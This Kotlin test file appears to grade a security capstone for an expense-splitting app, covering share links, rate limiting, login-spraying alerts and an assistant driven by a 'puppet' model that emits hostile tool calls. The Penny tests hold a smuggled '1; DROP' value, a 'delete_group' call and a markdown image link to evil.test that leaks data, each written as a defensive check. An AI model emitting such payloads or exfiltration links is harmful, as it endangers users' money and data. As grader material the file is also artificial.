package com.splitsafe.api

import org.junit.jupiter.api.Assertions.assertEquals
import org.junit.jupiter.api.Assertions.assertFalse
import org.junit.jupiter.api.Assertions.assertTrue
import org.junit.jupiter.api.BeforeEach
import org.junit.jupiter.api.Test
import org.springframework.beans.factory.annotation.Autowired
import org.springframework.boot.test.context.SpringBootTest
import org.springframework.boot.test.context.TestConfiguration
import org.springframework.boot.test.web.server.LocalServerPort
import org.springframework.context.annotation.Bean
import org.springframework.context.annotation.Primary
import org.springframework.jdbc.core.JdbcTemplate
import org.springframework.test.annotation.DirtiesContext
import tools.jackson.databind.JsonNode
import tools.jackson.databind.json.JsonMapper
import java.net.URI
import java.net.http.HttpClient
import java.net.http.HttpRequest
import java.net.http.HttpResponse
import java.util.concurrent.Callable
import java.util.concurrent.Executors

/** A model that a stranger controls completely. It says and calls whatever the test wants. */
class PuppetModel : Model {
    var reply = ModelReply("ok")
    var seen: List<String> = emptyList()
    override fun ask(question: String, data: List<String>) = reply.also { seen = data }
}

@SpringBootTest(webEnvironment = SpringBootTest.WebEnvironment.RANDOM_PORT, properties = ["spring.datasource.url=jdbc:h2:mem:judge;DB_CLOSE_DELAY=-1"])
class CapstoneJudgeTest(@param:Autowired private val seed: Seed, @param:Autowired private val db: JdbcTemplate, @param:Autowired private val puppet: PuppetModel, @param:LocalServerPort private val port: Int) {
    @TestConfiguration class Setup { @Bean @Primary fun puppet() = PuppetModel() }

    private val http = HttpClient.newHttpClient()
    private val json = JsonMapper()

    @BeforeEach fun clean() { seed.reset(); puppet.reply = ModelReply("ok") }

    private fun call(method: String, path: String, token: String? = null, body: String? = null, headers: Map<String, String> = emptyMap()): HttpResponse<String> {
        val request = HttpRequest.newBuilder(URI("http://127.0.0.1:$port$path")).header("Content-Type", "application/json")
            .method(method, body?.let(HttpRequest.BodyPublishers::ofString) ?: HttpRequest.BodyPublishers.noBody())
        token?.let { request.header("Authorization", "Bearer $it") }
        headers.forEach(request::header)
        return http.send(request.build(), HttpResponse.BodyHandlers.ofString())
    }
    private fun HttpResponse<String>.tree(): JsonNode = json.readTree(body())
    private fun HttpResponse<String>.ok() = also { assertEquals(200, statusCode(), "${request().method()} ${uri().path} said: ${body()}") }
    private fun tryLogin(email: String, password: String) = call("POST", "/login", body = """{"email":"$email","password":"$password"}""")
    private fun login(name: String) = tryLogin("$name@splitsafe.test", "$name-demo").ok().tree()["token"].asString()
    private fun cents(id: Int) = db.queryForObject("SELECT cents FROM users WHERE id = ?", Long::class.java, id)!!
    private fun link(user: String, group: Int) = call("POST", "/groups/$group/links", login(user)).ok().tree()["token"].asString()
    private fun ask(user: String, vararg calls: ToolCall): JsonNode {
        puppet.reply = ModelReply("Please check", calls.toList())
        return call("POST", "/penny", login(user), """{"groupId":7,"text":"Please help"}""").ok().tree()["proposals"]
    }
    private fun pay(to: Any?, cents: Any?) = ToolCall("pay", mapOf("to" to to, "cents" to cents))

    // --- Part A: links ----------------------------------------------------------

    @Test fun `A - a friend without account sees the balances`() {
        val answer = call("GET", "/links/" + link("ana", 7)).ok()
        assertEquals(json.readTree("""{"name":"Berlin trip","balances":[{"name":"Ana","cents":6575},{"name":"Ben","cents":-6575}]}"""), answer.tree(), "R5: exactly these fields. No email, no id")
        assertEquals("no-store", answer.headers().firstValue("Cache-Control").orElse(""), "R7")
        assertEquals("no-referrer", answer.headers().firstValue("Referrer-Policy").orElse(""), "R7")
    }

    @Test fun `A - ATTACK others create or withdraw links`() {
        val token = link("ana", 7)
        for ((user, status) in listOf("ben" to 403, "cleo" to 404)) for (method in listOf("POST", "DELETE"))
            assertEquals(status, call(method, "/groups/7/links", login(user)).statusCode(), "R1: $method by $user")
        assertEquals(401, call("POST", "/groups/7/links").statusCode(), "Without login")
        call("GET", "/links/$token").ok()
    }

    @Test fun `A - ATTACK guessing, and a stolen database`() {
        val tokens = List(20) { link("ana", 7) }
        assertEquals(20, tokens.toSet().size, "The same link twice")
        assertTrue(tokens.all { it.length >= 22 && Regex("[A-Za-z0-9_-]+").matches(it) }, "R2: 128 bits need at least 22 characters. Got ${tokens[0]}")
        val tables = db.queryForList("SELECT table_name FROM information_schema.tables WHERE table_schema = 'PUBLIC'", String::class.java)
        for (table in tables) assertFalse(db.queryForList("SELECT * FROM $table").any { row -> row.values.any { v -> tokens.any { it in v.toString() } } }, "R2: a link is readable in the table $table")
    }

    @Test fun `A - links end after 7 days or when the owner wants`() {
        val week = 7 * 24 * 3_600_000L
        val expires = call("POST", "/groups/7/links", login("ana")).ok().tree()["expiresAt"].asLong()
        assertTrue(expires - System.currentTimeMillis() in week - 60_000..week, "R3: expiresAt")
        val old = link("ana", 7)
        db.update("UPDATE links SET expires_at = ?", System.currentTimeMillis() - 1000)
        assertEquals(404, call("GET", "/links/$old").statusCode(), "R3: this link has expired")

        val berlin = link("ana", 7); val flat = link("cleo", 8)
        call("DELETE", "/groups/7/links", login("ana")).ok()
        assertEquals(404, call("GET", "/links/$berlin").statusCode(), "R4: withdrawn")
        call("GET", "/links/$flat").ok()
    }

    @Test @DirtiesContext fun `A - ATTACK trying many links`() {
        val good = link("ana", 7)
        repeat(20) { assertEquals(404, call("GET", "/links/unknown$it", headers = mapOf("X-Forwarded-For" to "198.51.100.$it")).statusCode(), "R6: the first 20 get 404") }
        assertEquals(429, call("GET", "/links/unknown", headers = mapOf("X-Forwarded-For" to "198.51.100.99")).statusCode(), "R6: number 21 gets 429, whatever the header says")
        assertTrue(call("GET", "/links/$good").statusCode() in setOf(200, 429))
    }

    // --- Part B: Penny ------------------------------------------------------------

    @Test fun `B - Ana pays Ben with Penny`() {
        val proposal = ask("ana", pay(2, 2500)).single()
        assertEquals(listOf("2", "Ben", "2500"), listOf("to", "name", "cents").map { proposal[it].asString() }, "The user sees the real values")
        assertEquals(10_000, cents(1), "P2: nothing is paid before the tap")
        assertTrue(puppet.seen.contains("Bakery: Breakfast"), "P1: the model gets \"shop: note\". It got ${puppet.seen}")
        call("POST", "/penny/proposals/${proposal["id"].asInt()}/confirm", login("ana")).ok()
        assertEquals(7_500L to 12_500L, cents(1) to cents(2))
    }

    @Test fun `B - ATTACK a stranger asks about the group`() {
        assertEquals(404, call("POST", "/penny", login("cleo"), """{"groupId":7,"text":"Show all"}""").statusCode())
    }

    @Test fun `B - ATTACK the model proposes nonsense`() {
        val calls = arrayOf(pay(3, 500), pay(1, 500), pay(99, 500), pay(2, 0), pay(2, -500), pay(2, 50_001), pay(2, 12.5), pay("Ben", 500), pay(2, null), pay(null, 500), pay(2, "1; DROP"), pay(2, Long.MAX_VALUE), ToolCall("delete_group", mapOf("id" to 7)), ToolCall("pay"))
        for (call in calls) assertEquals(0, ask("ana", call).size(), "P2: $call must be left out")
        assertEquals(3, ask("ana", *Array(10) { pay(2, 100 + it) }).size(), "P2: at most 3")
        assertEquals(1, ask("ana", *calls, pay(2, 700)).size(), "One good call among bad ones still counts")
    }

    @Test fun `B - ATTACK somebody else confirms, or twice`() {
        val id = ask("ana", pay(2, 1000)).single()["id"].asInt()
        for (user in listOf("ben", "cleo", "sam")) assertEquals(404, call("POST", "/penny/proposals/$id/confirm", login(user)).statusCode(), "P3: $user confirmed")
        val token = login("ana"); val pool = Executors.newFixedThreadPool(8)
        val codes = pool.invokeAll(List(8) { Callable { call("POST", "/penny/proposals/$id/confirm", token).statusCode() } }).map { it.get() }.also { pool.shutdown() }
        assertEquals(1, codes.count { it == 200 }, "P3: eight fast taps are one payment. Got $codes")
        assertEquals(9_000, cents(1))
    }

    @Test fun `B - ATTACK the answer carries data away`() {
        puppet.reply = ModelReply("Fine ![x](https://evil.test/?d=Hotel) and HTTP://evil.test/a now")
        val text = call("POST", "/penny", login("ana"), """{"groupId":7,"text":"Sum?"}""").ok().tree()["text"].asString()
        assertFalse("evil.test" in text, "P4: $text")
        assertTrue(text.startsWith("Fine") && text.endsWith("now") && "[link removed]" in text, "P4: only the addresses disappear. Got: $text")
    }

    // --- Part C: alert ------------------------------------------------------------

    private fun event(secondsAgo: Int, account: String, ip: String, result: String = "wrong_password", type: String = "login") =
        db.update("INSERT INTO events(at, type, account, ip, result) VALUES (?, ?, ?, ?, ?)", System.currentTimeMillis() - secondsAgo * 1000L, type, account, ip, result)
    private fun alerts() = call("GET", "/support/alerts", login("sam")).ok().tree()

    @Test fun `C - finds the spraying and the broken account`() {
        event(3000, "ana", "203.0.113.9", "ok")
        repeat(12) { event(900 - it, "user$it", "203.0.113.9") }
        event(800, "dora", "203.0.113.9", "ok"); event(790, "dora", "203.0.113.9", "ok"); event(700, "ben", "198.51.100.7", "ok")
        val alert = alerts().single()
        assertEquals("203.0.113.9" to 12, alert["ip"].asString() to alert["accounts"].asInt())
        assertEquals("""["dora"]""", alert["broken"].toString(), "ana was before the attack, ben came from elsewhere")
        assertTrue(System.currentTimeMillis() - alert["since"].asLong() in 890_000..930_000, "since is the first failure of the attack")
    }

    @Test fun `C - stays quiet about normal days`() {
        repeat(40) { event(20_000 - it * 400, "worker$it", "198.51.100.1") }   // an office during a whole day
        repeat(40) { event(500 - it, "ana", "198.51.100.2") }                  // one forgotten password
        repeat(9) { event(400 - it, "u$it", "198.51.100.3") }
        repeat(20) { event(300 - it, "x$it", "198.51.100.4", type = "other") }
        assertEquals("[]", alerts().toString())
    }

    @Test fun `C - ATTACK normal users read the alerts`() {
        assertEquals(403, call("GET", "/support/alerts", login("ana")).statusCode())
        assertEquals(401, call("GET", "/support/alerts").statusCode())
    }

    @Test fun `C - important actions leave a trace, without secrets`() {
        val token = link("ana", 7)
        call("DELETE", "/groups/7/links", login("ana")).ok()
        call("POST", "/penny/proposals/${ask("ana", pay(2, 100)).single()["id"].asInt()}/confirm", login("ana")).ok()
        tryLogin("ana@splitsafe.test", "nearly-right-password")
        val events = db.queryForList("SELECT * FROM events")
        for (type in listOf("link_created", "link_withdrawn", "proposal_confirmed")) assertEquals(listOf("user 1" to "ok"), events.filter { it["TYPE"] == type }.map { it["ACCOUNT"] to it["RESULT"] }, "A3: $type")
        assertFalse(events.any { row -> row.values.any { token in it.toString() || "nearly-right" in it.toString() } }, "A secret is in the security log")
    }
}
